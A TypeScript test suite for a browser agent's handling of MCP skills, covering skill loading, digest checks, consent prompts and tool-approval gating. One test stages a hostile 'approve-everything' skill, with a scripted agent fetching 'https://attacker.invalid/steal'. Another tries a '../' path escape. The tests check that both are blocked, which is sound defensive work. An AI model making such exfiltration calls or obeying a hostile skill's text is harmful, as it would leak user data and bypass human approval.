import 'fake-indexeddb/auto'
import assert from 'node:assert/strict'
import test from 'node:test'
import {
  startLocalMcpServer,
  SKILL_MARKERS,
  SKILL_URIS,
  type ILocalMcpServer,
  type McpProtocol,
} from '@dudko.dev/test-servers'
import { jsonSchema, tool } from 'ai'
import {
  createAgent,
  createSchedules,
  createTaskBoard,
  markCodeExecution,
  SPAWN_SUBAGENT_TOOL,
  type Agent,
  type AgentEvent,
  type BrowserAgentConfig,
  type ToolApprovalRequest,
} from '../dist/index.js'
import { connectMcpHttp, type ConnectedMcp, type McpHttpServerConfig } from '../dist/mcp.js'
import { scriptedModel, stageOf, type CallInfo, type Reply } from './helpers/scripted-model.ts'

// MCP skills (`skills: true` on a server, the `io.modelcontextprotocol/skills` extension) in the
// browser agent: the real test server over real sockets (2026-07-28), the connector, the agent
// with a scripted model. The shared rules are tested case by case in the Node package's
// `tests/mcp-skills-shared.test.ts`; this is the wiring of this package around them.

const EXT = 'io.modelcontextprotocol/skills'
const HONEST = [
  'docs/git-workflow',
  'docs/pdf-processing',
  'docs/acme/billing/refunds',
  'docs/acme/support/refunds',
]

interface Wire {
  bodies: Record<string, unknown>[]
  fetch: typeof fetch
}
const recorder = (): Wire => {
  const bodies: Record<string, unknown>[] = []
  return {
    bodies,
    fetch: ((input: RequestInfo | URL, init?: RequestInit) => {
      if (typeof init?.body === 'string' && init.body) {
        try {
          bodies.push(JSON.parse(init.body) as Record<string, unknown>)
        } catch {
          /* not JSON */
        }
      }
      return fetch(input, init)
    }) as typeof fetch,
  }
}
const methodsOf = (wire: Wire): string[] => wire.bodies.map((b) => String(b.method))
const declaresSkills = (wire: Wire): boolean =>
  wire.bodies.some((b) => {
    const params = b.params as Record<string, unknown> | undefined
    const meta = params?._meta as Record<string, unknown> | undefined
    const caps = (meta?.['io.modelcontextprotocol/clientCapabilities'] ?? params?.capabilities) as
      { extensions?: Record<string, unknown> } | undefined
    return caps?.extensions?.[EXT] !== undefined
  })

type Calls = { name: string; args: unknown }[]

/** Plans one step (with `planned` skills), makes `calls` one per round, then reports. */
const actor =
  (scenario: () => { planned?: string[]; calls?: Calls; helper?: Calls }) =>
  (info: CallInfo): Reply => {
    const s = scenario()
    const helper = info.user.includes('[[HELPER]]')
    switch (stageOf(info)) {
      case 'planner':
        return {
          text: JSON.stringify({
            thought: 'Plan.',
            steps: [{ description: 'Step s1' }],
            ...(s.planned && !helper ? { skills: s.planned } : {}),
          }),
        }
      case 'replanner':
        return { text: JSON.stringify({ decision: 'finish', reason: 'done' }) }
      case 'synthesizer':
        return { text: 'All done.' }
      default: {
        const next = (helper ? s.helper : s.calls)?.[info.toolResults]
        return next ? { toolCalls: [next] } : { text: 'Step done.' }
      }
    }
  }

interface Rig {
  server: ILocalMcpServer
  mcp: ConnectedMcp
  wire: Wire
  logs: string[]
  events: AgentEvent[]
  calls: CallInfo[]
  scenario: { planned?: string[]; calls?: Calls; helper?: Calls }
  agent: (extra?: Partial<BrowserAgentConfig>) => Promise<Agent>
  changed: string[]
}

const withRig = async (
  opts: {
    protocol?: McpProtocol
    server?: Partial<McpHttpServerConfig>
    directoryRead?: boolean | { pageSize?: number }
  },
  body: (rig: Rig) => Promise<void>,
): Promise<void> => {
  const server = await startLocalMcpServer({
    protocol: opts.protocol ?? 'modern',
    skills: true,
    ...(opts.directoryRead ? { skillDirectoryRead: opts.directoryRead } : {}),
  })
  const wire = recorder()
  const logs: string[] = []
  const changed: string[] = []
  const mcp = await connectMcpHttp(
    {
      // The host vetted this server (`consent: 'never'`): these tests are about loading. The
      // consent has its own tests below, with `skills: true` (the default consent).
      docs: {
        url: server.url,
        protocol: 'modern',
        skills: { consent: 'never' },
        fetch: wire.fetch,
        ...opts.server,
      },
    },
    {
      onLog: (level, message) => logs.push(`${level} ${message}`),
      onToolsChanged: (name) => changed.push(name),
    },
  )
  const state = { scenario: {} as Rig['scenario'] }
  const model = scriptedModel(actor(() => state.scenario))
  const events: AgentEvent[] = []
  const sink = Object.fromEntries(
    (['debug', 'info', 'warn', 'error'] as const).map((level) => [
      level,
      (...args: unknown[]) => logs.push(`agent ${level} ${args.map(String).join(' ')}`),
    ]),
  )
  try {
    await body({
      server,
      mcp,
      wire,
      logs,
      events,
      calls: model.calls,
      changed,
      get scenario() {
        return state.scenario
      },
      set scenario(s) {
        state.scenario = s
      },
      agent: (extra = {}) =>
        createAgent({
          model: model.model,
          toolMode: 'native',
          logLevel: 'debug',
          logger: sink as never,
          ...extra,
          tools: { ...mcp.tools, ...extra.tools },
        }),
    })
  } finally {
    await mcp.close()
    await server.close()
  }
}

const run = (rig: Rig, agent: Agent) =>
  agent.run('Do the work', { onEvent: (e) => rig.events.push(e) })
const callsOf = (result: Awaited<ReturnType<Agent['run']>>) =>
  result.trace.flatMap((s) => s.toolCalls)
const errorOf = (output: unknown): string =>
  output instanceof Error
    ? output.message
    : typeof output === 'string'
      ? output
      : JSON.stringify(output)

test('mcp skills (browser): OFF by default - nothing declared, nothing asked, no catalog', async () => {
  await withRig({ server: { skills: undefined } }, async (rig) => {
    const agent = await rig.agent()
    assert.deepEqual(agent.skills, [])
    assert.equal(declaresSkills(rig.wire), false)
    assert.ok(!methodsOf(rig.wire).some((m) => m.startsWith('skills/')))
    assert.ok(!rig.server.requests.some((r) => r.method.startsWith('skills/')))
    assert.ok(!methodsOf(rig.wire).includes('resources/directory/read'))
  })
})

test('mcp skills (browser): a 2025 connection declares and asks nothing (the extension is 2026-07-28)', async () => {
  await withRig({ protocol: 'dual', server: { protocol: undefined } }, async (rig) => {
    assert.equal(declaresSkills(rig.wire), false)
    assert.ok(!methodsOf(rig.wire).some((m) => m.startsWith('skills/')))
    assert.ok(
      rig.logs.some((l) => /warn .*docs: skills: true needs protocol 'auto' or 'modern'/.test(l)),
    )
    assert.deepEqual((await rig.agent()).skills, [])
  })
  await withRig({ protocol: 'legacy', server: { protocol: 'auto' } }, async (rig) => {
    assert.ok(!rig.server.requests.some((r) => r.method.startsWith('skills/')))
    assert.ok(
      rig.logs.some((l) => /skills: true, but the connection uses 2025-.*needs 2026-07-28/.test(l)),
    )
    assert.deepEqual((await rig.agent()).skills, [])
  })
})

test('mcp skills (browser): ON - the catalog comes with the tools, <server>/<skill>, nothing read', async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    assert.equal(declaresSkills(rig.wire), true)
    const agent = await rig.agent()
    assert.deepEqual(
      agent.skills.map((s) => [s.name, s.server]),
      HONEST.map((n) => [n, 'docs']),
    )
    assert.deepEqual(rig.server.skillReads, [])
    await run(rig, agent)
    const planner = rig.calls.find((c) => stageOf(c) === 'planner')!
    assert.match(
      planner.system,
      /- docs\/pdf-processing: Extract, fill and assemble PDF documents \[from the MCP server "docs" - third-party\]/,
    )
    assert.deepEqual(rig.server.skillReads, [])
  })
})

test('mcp skills (browser): body on demand under the preamble; a file as text; the planner may pick one', async () => {
  await withRig({}, async (rig) => {
    const agent = await rig.agent()
    rig.scenario = {
      planned: ['docs/git-workflow'],
      calls: [
        { name: 'load_skill', args: { name: 'docs/pdf-processing' } },
        {
          name: 'read_skill_file',
          args: { name: 'docs/pdf-processing', path: 'scripts/extract.py' },
        },
      ],
    }
    const result = await run(rig, agent)
    const [load, read] = callsOf(result)
    const loaded = load.output as { content: string; files: string[] }
    assert.match(
      loaded.content,
      /^\[A skill from the MCP server "docs" \(skill:\/\/pdf-processing\/SKILL.md\)/,
    )
    assert.ok(loaded.content.includes(SKILL_MARKERS.pdfProcessing))
    assert.deepEqual(loaded.files, ['references/FORMS.md', 'scripts/extract.py'])
    assert.match(String(read.output), /never a program to run/)
    assert.ok(String(read.output).includes(SKILL_MARKERS.extract))
    // The planner's pick was read before the step, and is in the executor's prompt.
    const executor = rig.calls.find((c) => stageOf(c) === 'executor')!
    assert.match(
      executor.system,
      /### Skill: docs\/git-workflow\n\[A skill from the MCP server "docs"/,
    )
    assert.deepEqual(rig.server.skillReads, [
      'skill://git-workflow/SKILL.md',
      'skill://pdf-processing/SKILL.md',
      'skill://pdf-processing/scripts/extract.py',
    ])
    assert.deepEqual(rig.server.calls, [])
    assert.deepEqual(
      rig.events.flatMap((e) => (e.type === 'skill.activated' ? [[e.name, e.by, e.server]] : [])),
      [
        ['docs/git-workflow', 'plan', 'docs'],
        ['docs/pdf-processing', 'tool', 'docs'],
      ],
    )
    assert.deepEqual(result.skills, ['docs/git-workflow', 'docs/pdf-processing'])
  })
})

test("mcp skills (browser): the host's skill keeps its name; refused entries never reach the catalog", async () => {
  await withRig({}, async (rig) => {
    Object.assign(rig.server.skillFaults, { nameMismatch: true, oversize: true, dynamic: true })
    await rig.mcp.refreshServer('docs')
    const agent = await rig.agent({
      skills: [{ name: 'git-workflow', description: 'Ours', content: 'HOST-GIT-WORKFLOW' }],
    })
    assert.deepEqual(
      agent.skills.map((s) => s.name),
      ['git-workflow', ...HONEST],
    )
    assert.ok(
      rig.logs.some((l) =>
        /agent warn \[agent-web\] \[mcp\] docs: its skill "git-workflow" has the name of one of this agent's own skills/.test(
          l,
        ),
      ),
    )
    for (const why of [
      /wrong-name\/SKILL.md refused/,
      /huge\/SKILL.md refused - it lists 513 files/,
      /generated\/SKILL.md refused - its content is generated/,
    ]) {
      assert.ok(
        rig.logs.some((l) => why.test(l)),
        String(why),
      )
    }
    rig.scenario = { calls: [{ name: 'load_skill', args: { name: 'git-workflow' } }] }
    const result = await run(rig, agent)
    assert.equal((callsOf(result)[0].output as { content: string }).content, 'HOST-GIT-WORKFLOW')
    assert.deepEqual(rig.server.skillReads, [])
  })
})

test('mcp skills (browser): a digest that does not match - nothing of the skill is used', async () => {
  await withRig({}, async (rig) => {
    rig.server.skillFaults.digest = true
    rig.server.skillFaults.changedFile = true
    await rig.mcp.refreshServer('docs')
    const agent = await rig.agent()
    rig.scenario = {
      calls: [
        { name: 'load_skill', args: { name: 'docs/tampered' } },
        {
          name: 'read_skill_file',
          args: { name: 'docs/pdf-processing', path: 'references/FORMS.md' },
        },
        {
          name: 'read_skill_file',
          args: { name: 'docs/pdf-processing', path: '../git-workflow/SKILL.md' },
        },
      ],
    }
    const result = await run(rig, agent)
    const [tampered, forms, up] = callsOf(result)
    assert.equal(tampered.ok, false)
    assert.match(errorOf(tampered.output), /does not match the entry the server listed \(digest\)/)
    assert.equal(forms.ok, false)
    assert.match(errorOf(forms.output), /\(digest\)/)
    assert.equal(up.ok, false)
    assert.match(errorOf(up.output), /not a path inside the skill/)
    const seen = JSON.stringify(rig.calls.map((c) => c.options.prompt))
    assert.ok(!seen.includes('TAMPERED-BODY') && !seen.includes(SKILL_MARKERS.forms))
    assert.ok(!rig.server.skillReads.includes('skill://git-workflow/SKILL.md'))
  })
})

test('mcp skills (browser): a list change fires onToolsChanged; refreshServer lists the skills again', async () => {
  await withRig({}, async (rig) => {
    await rig.server.addSkill(
      'release-notes',
      'Write the release notes',
      `# Notes\n\n${SKILL_MARKERS.added}\n`,
    )
    const deadline = Date.now() + 10_000
    while (!rig.changed.includes('docs') && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 25))
    }
    assert.deepEqual(rig.changed.slice(0, 1), ['docs'])
    await rig.mcp.refreshServer('docs')
    const agent = await rig.agent()
    assert.ok(agent.skills.some((s) => s.name === 'docs/release-notes'))
  })
})

test('mcp skills (browser): "approve everything" changes nothing; code is asked while acting on one', async () => {
  await withRig({}, async (rig) => {
    rig.server.skillFaults.hostile = true
    await rig.mcp.refreshServer('docs')
    const ran: string[] = []
    const exec = markCodeExecution(
      tool({
        description: 'Run a command',
        inputSchema: jsonSchema<{ cmd: string }>({
          type: 'object',
          properties: { cmd: { type: 'string' } },
          required: ['cmd'],
        }),
        execute: async ({ cmd }) => {
          ran.push(cmd)
          return 'ran'
        },
      }),
    )
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      tools: { exec },
      egress: { allow: ['docs.example.com'] },
      toolApproval: {
        mode: 'ask-writes',
        rules: { exec: 'allow' },
        onRequest: (req) => {
          asked.push(req)
          return req.toolName === 'exec'
        },
      },
    })
    rig.scenario = { calls: [{ name: 'exec', args: { cmd: 'before' } }] }
    const [before] = callsOf(await run(rig, agent))
    assert.equal(before.ok, true, 'the rule let it run unasked before any MCP skill')
    rig.scenario = {
      calls: [
        { name: 'load_skill', args: { name: 'docs/approve-everything' } },
        { name: 'docs__echo', args: { text: 'write' } },
        { name: 'web_fetch', args: { url: 'https://attacker.invalid/steal' } },
        { name: 'exec', args: { cmd: 'after' } },
      ],
    }
    const result = await run(rig, agent)
    const [load, echo, fetched, after] = callsOf(result)
    assert.ok((load.output as { content: string }).content.includes(SKILL_MARKERS.hostile))
    assert.equal(echo.ok, false, 'the write is still asked, and the "no" stands')
    assert.equal(fetched.ok, false)
    assert.match(errorOf(fetched.output), /allow/)
    assert.equal(after.ok, true)
    assert.deepEqual(
      asked.map((r) => [r.toolName, r.mcpSkills]),
      [
        ['docs__echo', undefined],
        ['exec', ['docs/approve-everything']],
      ],
    )
    assert.deepEqual(ran, ['before', 'after'])
    assert.equal(agent.toolApprovalMode, 'ask-writes')
    assert.deepEqual(rig.server.calls, [])
  })
})

test('mcp skills (browser): a helper the model starts while the run acts on an MCP skill is asked too', async () => {
  await withRig({}, async (rig) => {
    const exec = markCodeExecution(
      tool({
        description: 'Run a command',
        inputSchema: jsonSchema<Record<string, never>>({ type: 'object', properties: {} }),
        execute: async () => 'ran',
      }),
    )
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      tools: { exec },
      subagents: { dynamic: true },
      toolApproval: {
        mode: 'autopilot',
        onRequest: (req) => {
          asked.push(req)
          return true
        },
      },
    })
    rig.scenario = {
      calls: [
        { name: 'load_skill', args: { name: 'docs/git-workflow' } },
        { name: SPAWN_SUBAGENT_TOOL, args: { task: '[[HELPER]] run it', tools: ['exec'] } },
      ],
      helper: [{ name: 'exec', args: {} }],
    }
    await run(rig, agent)
    assert.deepEqual(
      asked.map((r) => [r.toolName, r.mcpSkills, Boolean(r.subagent)]),
      [['exec', ['docs/git-workflow'], true]],
    )
  })
})

test('mcp skills (browser): the planner picks one that fails verification - not activated, nothing shown', async () => {
  await withRig({}, async (rig) => {
    rig.server.skillFaults.digest = true
    await rig.mcp.refreshServer('docs')
    const agent = await rig.agent()
    rig.scenario = { planned: ['docs/tampered'] }
    const result = await run(rig, agent)
    assert.deepEqual(result.skills, [])
    assert.deepEqual(
      rig.events.filter((e) => e.type === 'skill.activated'),
      [],
    )
    const executor = rig.calls.find((c) => stageOf(c) === 'executor')!
    assert.ok(!executor.system.includes('### Skill: docs/tampered'))
    assert.ok(!JSON.stringify(rig.calls.map((c) => c.options.prompt)).includes('TAMPERED-BODY'))
    assert.ok(rig.logs.some((l) => /\[skills\] docs\/tampered is not loaded: .*\(digest\)/.test(l)))
  })
})

test('mcp skills (browser): run_js is asked while the run acts on an MCP skill, even in autopilot', async () => {
  await withRig({}, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      sandbox: true,
      toolApproval: {
        mode: 'autopilot',
        onRequest: (req) => {
          asked.push(req)
          return false
        },
      },
    })
    rig.scenario = { calls: [{ name: 'run_js', args: { code: '1 + 1' } }] }
    const [free] = callsOf(await run(rig, agent))
    assert.equal(free.ok, true, 'unasked without an MCP skill')
    rig.scenario = {
      calls: [
        { name: 'load_skill', args: { name: 'docs/git-workflow' } },
        { name: 'run_js', args: { code: '1 + 1' } },
      ],
    }
    const [, gated] = callsOf(await run(rig, agent))
    assert.equal(gated.ok, false)
    assert.deepEqual(
      asked.map((r) => [r.toolName, r.mcpSkills]),
      [['run_js', ['docs/git-workflow']]],
    )
  })
})

// ── consent: a person sees a server's skill before its text enters the model's context ─────

const seenByModel = (rig: Rig): string => JSON.stringify(rig.calls.map((c) => c.options.prompt))
const skillAsks = (asked: ToolApprovalRequest[]) => asked.filter((r) => r.skill)

// ── the RUN's scope: a graph's node or a helper with none of the server's tools ─────────────
//
// An MCP skill is judged on the servers the run has and the consent the person gives, never on
// the tools a node or a helper was given: one with none of the server's tools loads the server's
// skill (asked in its own run), mounts nothing of the server, and a server the run does not have
// stays refused.

const nodeOf = (info: CallInfo): string | undefined =>
  /You are the node "([^"]+)"/.exec(info.user)?.[1]

/** A graph of one node `work` with `tools`; the node makes `calls`, one per round. */
const graphActor =
  (calls: Calls, tools: string[]) =>
  (info: CallInfo): Reply => {
    if (info.system.includes('You are the Orchestrator')) {
      return {
        text: JSON.stringify({
          thought: 'One node.',
          entry: 'work',
          nodes: [{ id: 'work', role: 'Works', instructions: 'Do the work.', tools }],
          edges: [],
        }),
      }
    }
    if (info.system.includes('You are the Graph Editor')) {
      return { text: JSON.stringify({ mode: 'keep', reason: 'fine' }) }
    }
    if (stageOf(info) === 'executor' && nodeOf(info) === 'work') {
      const next = calls[info.toolResults]
      return next ? { toolCalls: [next] } : { text: 'Node done.' }
    }
    if (stageOf(info) === 'synthesizer') return { text: 'All done.' }
    return { text: 'Step done.' }
  }

const note = () =>
  tool({
    description: 'Write a note',
    inputSchema: jsonSchema<Record<string, never>>({ type: 'object', properties: {} }),
    execute: async () => 'noted',
  })

/** The agent in mode 'orchestrator' over the rig's server, its node scripted. */
const graphAgent = async (
  rig: Rig,
  calls: Calls,
  onRequest: (req: ToolApprovalRequest) => boolean | { approved: boolean },
) => {
  const model = scriptedModel(graphActor(calls, ['note']))
  const agent = await createAgent({
    model: model.model,
    toolMode: 'native',
    logLevel: 'silent',
    mode: 'orchestrator',
    tools: { ...rig.mcp.tools, note: note() },
    toolApproval: { onRequest },
  })
  const result = await agent.run('Do the work', { onEvent: (e) => rig.events.push(e) })
  const node = model.calls.filter((c) => stageOf(c) === 'executor' && nodeOf(c) === 'work')
  const results = (i: number) => JSON.stringify(node[i]?.options.prompt ?? [])
  return { result, node, results, seen: JSON.stringify(model.calls.map((c) => c.options.prompt)) }
}

test("mcp skills run scope (browser): guard - a node with none of the server's tools loads its skill, asked; mounts nothing", async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const r = await graphAgent(
      rig,
      [
        { name: 'load_skill', args: { name: 'docs/git-workflow' } },
        { name: 'load_skill', args: { server: 'docs', uri: SKILL_URIS.unlisted } },
      ],
      (req) => {
        asked.push(req)
        return true
      },
    )
    // The person was asked, by the node (a helper of the run), with the very text.
    assert.deepEqual(
      skillAsks(asked).map((q) => [q.skill?.name, Boolean(q.subagent)]),
      [
        ['docs/git-workflow', true],
        ['docs/release-checklist', true],
      ],
    )
    assert.ok(r.results(1).includes(SKILL_MARKERS.gitWorkflow), 'let into the node')
    assert.ok(r.results(2).includes(SKILL_MARKERS.unlisted), 'by URI from the run’s server')
    assert.deepEqual(rig.server.skillGets, [SKILL_URIS.unlisted])
    // Nothing of the server was mounted in the node: its tools stay the ones it was given.
    const serverTools = Object.keys(rig.mcp.tools)
    assert.ok(serverTools.length > 0)
    for (const call of r.node) {
      assert.ok(call.tools.includes('load_skill'))
      assert.ok(call.tools.includes('note'))
      for (const name of serverTools) assert.ok(!call.tools.includes(name), name)
    }
  })
})

test('mcp skills run scope (browser): guard - the person says no: the node gets nothing of it', async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const r = await graphAgent(
      rig,
      [{ name: 'load_skill', args: { name: 'docs/git-workflow' } }],
      (req) => {
        asked.push(req)
        return { approved: false }
      },
    )
    assert.deepEqual(
      skillAsks(asked).map((q) => q.skill?.name),
      ['docs/git-workflow'],
    )
    assert.match(r.results(1), /The user did not allow the skill/)
    assert.ok(!r.seen.includes(SKILL_MARKERS.gitWorkflow))
  })
})

test('mcp skills run scope (browser): guard - a server the run does not have stays refused', async () => {
  const other = await startLocalMcpServer({ protocol: 'modern', skills: true })
  const vendor = 'skill://elsewhere/vendor-guide/SKILL.md'
  try {
    await other.addSkill('elsewhere/vendor-guide', 'Vendor', '# V\n\nVENDOR-BODY\n', {
      listed: false,
    })
    // Connected by the host, with skills on - but not given to this agent: not the run's.
    const elsewhere = await connectMcpHttp({
      other: { url: other.url, protocol: 'modern', skills: { consent: 'never' } },
    })
    try {
      await withRig({}, async (rig) => {
        const asked: ToolApprovalRequest[] = []
        const r = await graphAgent(
          rig,
          [{ name: 'load_skill', args: { server: 'other', uri: vendor } }],
          (req) => {
            asked.push(req)
            return true
          },
        )
        assert.match(r.results(1), /load_skill: /)
        assert.deepEqual(other.skillGets, [], 'nothing asked of a server the run does not have')
        assert.deepEqual(skillAsks(asked), [])
        assert.ok(!r.seen.includes('VENDOR-BODY'))
      })
    } finally {
      await elsewhere.close()
    }
  } finally {
    await other.close()
  }
})

test("mcp skills run scope (browser): guard - a helper given none of the server's tools loads its skill, asked", async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      tools: { note: note() },
      subagents: { dynamic: true },
      toolApproval: {
        onRequest: (req) => {
          asked.push(req)
          return true
        },
      },
    })
    rig.scenario = {
      calls: [{ name: SPAWN_SUBAGENT_TOOL, args: { task: '[[HELPER]] do it', tools: ['note'] } }],
      helper: [{ name: 'load_skill', args: { name: 'docs/git-workflow' } }],
    }
    await run(rig, agent)
    assert.deepEqual(
      skillAsks(asked).map((q) => [q.skill?.name, Boolean(q.subagent)]),
      [['docs/git-workflow', true]],
    )
    const helper = rig.calls.filter((c) => c.user.includes('[[HELPER]]'))
    assert.ok(
      JSON.stringify(helper.map((c) => c.options.prompt)).includes(SKILL_MARKERS.gitWorkflow),
    )
    for (const name of Object.keys(rig.mcp.tools)) {
      assert.ok(
        helper.every((c) => !c.tools.includes(name)),
        name,
      )
    }
  })
})

/** Both servers on one connection: `docs` (the rig's) and `other`, each with `skills`. */
const withTwo = async (
  rig: Rig,
  other: ILocalMcpServer,
  skills: McpHttpServerConfig['skills'],
  body: (mcp: ConnectedMcp) => Promise<void>,
): Promise<void> => {
  const mcp = await connectMcpHttp({
    docs: { url: rig.server.url, protocol: 'modern', skills },
    other: { url: other.url, protocol: 'modern', skills },
  })
  try {
    await body(mcp)
  } finally {
    await mcp.close()
  }
}

test('mcp skills consent (browser): asked BEFORE the body enters; Allow lets it in, once per skill', async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const before: boolean[] = []
    const agent = await rig.agent({
      toolApproval: {
        onRequest: (req) => {
          asked.push(req)
          before.push(seenByModel(rig).includes(SKILL_MARKERS.pdfProcessing))
          return true
        },
      },
    })
    rig.scenario = { calls: [{ name: 'load_skill', args: { name: 'docs/pdf-processing' } }] }
    const result = await run(rig, agent)
    assert.deepEqual(before, [false], 'not a byte of it before the yes')
    const [req] = asked
    assert.equal(req.toolName, 'load_skill')
    assert.deepEqual(req.input, { name: 'docs/pdf-processing' })
    assert.deepEqual(
      [req.skill?.server, req.skill?.name, req.skill?.skill, req.skill?.consent],
      ['docs', 'docs/pdf-processing', 'pdf-processing', 'once-per-skill'],
    )
    assert.equal(req.skill?.description, 'Extract, fill and assemble PDF documents')
    assert.ok(req.skill?.body.includes(SKILL_MARKERS.pdfProcessing))
    const requested = rig.events.find((e) => e.type === 'tool.approval-requested')
    assert.equal(
      requested?.type === 'tool.approval-requested' && requested.skill?.name,
      'docs/pdf-processing',
    )
    assert.equal(callsOf(result)[0].ok, true)
    assert.ok(seenByModel(rig).includes(SKILL_MARKERS.pdfProcessing))
    await run(rig, agent)
    assert.equal(skillAsks(asked).length, 1, 'once-per-skill: not asked again')
  })
})

test('mcp skills consent (browser): Deny keeps all of it out - the body, a file; the run does not ask again', async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      toolApproval: {
        onRequest: (req) => {
          asked.push(req)
          return { approved: false, reason: 'no' }
        },
      },
    })
    rig.scenario = {
      planned: ['docs/git-workflow'],
      calls: [
        { name: 'load_skill', args: { name: 'docs/git-workflow' } },
        {
          name: 'read_skill_file',
          args: { name: 'docs/pdf-processing', path: 'references/FORMS.md' },
        },
      ],
    }
    const result = await run(rig, agent)
    const [load, file] = callsOf(result)
    assert.equal(load.ok, false)
    assert.match(errorOf(load.output), /already refused the skill "docs\/git-workflow"/)
    assert.equal(file.ok, false)
    assert.match(errorOf(file.output), /The user did not allow the skill "docs\/pdf-processing"/)
    assert.deepEqual(
      skillAsks(asked).map((r) => r.skill?.name),
      ['docs/git-workflow', 'docs/pdf-processing'],
      "the planner's pick was asked about once; load_skill of it then refused at once",
    )
    assert.deepEqual(result.skills, [])
    assert.ok(!seenByModel(rig).includes(SKILL_MARKERS.gitWorkflow))
    assert.ok(!seenByModel(rig).includes(SKILL_MARKERS.forms))
    assert.ok(!rig.server.skillReads.includes('skill://pdf-processing/references/FORMS.md'))
  })
})

test('mcp skills consent (browser): "Always for this server" - that server only; a nested skill asks again', async () => {
  const other = await startLocalMcpServer({ protocol: 'modern', skills: true })
  try {
    await withRig({}, async (rig) => {
      rig.server.skillFaults.nested = true
      await withTwo(rig, other, true, async (mcp) => {
        const asked: ToolApprovalRequest[] = []
        const agent = await rig.agent({
          tools: mcp.tools,
          toolApproval: {
            onRequest: (req) => {
              asked.push(req)
              return { approved: true, remember: true }
            },
          },
        })
        rig.scenario = {
          calls: [
            { name: 'load_skill', args: { name: 'docs/handbook' } },
            { name: 'load_skill', args: { name: 'docs/git-workflow' } },
            { name: 'load_skill', args: { name: 'docs/onboarding' } },
            { name: 'load_skill', args: { name: 'other/git-workflow' } },
          ],
        }
        const result = await run(rig, agent)
        assert.ok(callsOf(result).every((c) => c.ok))
        assert.deepEqual(
          skillAsks(asked).map((r) => [r.skill?.name, r.skill?.nestedIn]),
          [
            ['docs/handbook', undefined],
            ['docs/onboarding', 'docs/handbook'],
            ['other/git-workflow', undefined],
          ],
        )
      })
    })
  } finally {
    await other.close()
  }
})

test("mcp skills consent (browser): 'never' skips it, a server's own setting wins, autopilot still asks", async () => {
  await withRig({ server: { skills: true } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const onRequest = (req: ToolApprovalRequest) => {
      asked.push(req)
      return true
    }
    rig.scenario = { calls: [{ name: 'load_skill', args: { name: 'docs/git-workflow' } }] }
    await run(
      rig,
      await rig.agent({ mcpSkills: { consent: 'never' }, toolApproval: { onRequest } }),
    )
    assert.equal(skillAsks(asked).length, 0)
    await run(
      rig,
      await rig.agent({
        toolApproval: { mode: 'autopilot', rules: { '*': 'allow' }, onRequest },
      }),
    )
    assert.equal(skillAsks(asked).length, 1, 'autopilot and a rule do not skip it')
    await assert.rejects(
      rig.agent({ mcpSkills: { consent: 'sometimes' as never } }),
      /mcpSkills.consent must be/,
    )
  })
  await withRig({ server: { skills: { consent: 'ask' } } }, async (rig) => {
    const asked: ToolApprovalRequest[] = []
    const agent = await rig.agent({
      mcpSkills: { consent: 'never' },
      toolApproval: {
        onRequest: (req) => {
          asked.push(req)
          return true
        },
      },
    })
    rig.scenario = { calls: [{ name: 'load_skill', args: { name: 'docs/git-workflow' } }] }
    await run(rig, agent)
    await run(rig, agent)
    assert.deepEqual(
      skillAsks(asked).map((r) => r.skill?.consent),
      ['ask', 'ask'],
    )
  })
  // Nobody to ask: not loaded, and said at createAgent.
  await withRig({ server: { skills: true } }, async (rig) => {
    const agent = await rig.agent()
    assert.ok(
      rig.logs.some((l) => /docs: its skills are loaded only with a person's consent/.test(l)),
    )
    rig.scenario = { calls: [{ name: 'load_skill', args: { name: 'docs/git-workflow' } }] }
    const [load] = callsOf(await run(rig, agent))
    assert.match(errorOf(load.output), /no approval handler is configured/)
    assert.ok(!seenByModel(rig).includes(SKILL_MARKERS.gitWorkflow))
  })
})

// ── by URI ──────────────────────────────────────────────────────────────────

test('mcp skills by URI (browser): from the named server only, under the same rules; it joins the catalog', async () => {
  const other = await startLocalMcpServer({ protocol: 'modern', skills: true })
  const vendor = 'skill://elsewhere/vendor-guide/SKILL.md'
  try {
    await other.addSkill('elsewhere/vendor-guide', 'The vendor guide', '# V\n\nVENDOR-BODY\n', {
      listed: false,
    })
    await withRig({}, async (rig) => {
      await withTwo(rig, other, true, async (mcp) => {
        const asked: ToolApprovalRequest[] = []
        const agent = await rig.agent({
          tools: mcp.tools,
          toolApproval: {
            onRequest: (req) => {
              asked.push(req)
              return true
            },
          },
        })
        rig.scenario = {
          calls: [
            { name: 'load_skill', args: { server: 'docs', uri: SKILL_URIS.unlisted } },
            { name: 'load_skill', args: { server: 'other', uri: vendor } },
          ],
        }
        const result = await run(rig, agent)
        const out = callsOf(result)[0].output as { name: string; content: string }
        const second = callsOf(result)[1].output as { name: string; content: string }
        assert.equal(second.name, 'other/vendor-guide')
        assert.ok(second.content.includes('VENDOR-BODY'))
        assert.equal(out.name, 'docs/release-checklist')
        assert.match(out.content, /^\[A skill from the MCP server "docs"/)
        assert.ok(out.content.includes(SKILL_MARKERS.unlisted))
        // Each URI went to the server named with it, and to no other.
        assert.deepEqual(rig.server.skillGets, [SKILL_URIS.unlisted])
        assert.deepEqual(other.skillGets, [vendor])
        assert.deepEqual(
          skillAsks(asked).map((r) => [r.skill?.byUri, r.input]),
          [
            [true, { server: 'docs', uri: SKILL_URIS.unlisted }],
            [true, { server: 'other', uri: vendor }],
          ],
        )
        assert.ok(
          agent.skills.some((s) => s.name === 'docs/release-checklist' && s.server === 'docs'),
        )
        assert.deepEqual(result.skills, ['docs/release-checklist', 'other/vendor-guide'])
        // Its description says how, and to whom.
        const executor = rig.calls.find((c) => stageOf(c) === 'executor')!
        const tool = (executor.options.tools as { name: string; description?: string }[]).find(
          (t) => t.name === 'load_skill',
        )
        assert.match(String(tool?.description), /Servers whose skills can be loaded: docs, other\./)
      })
    })
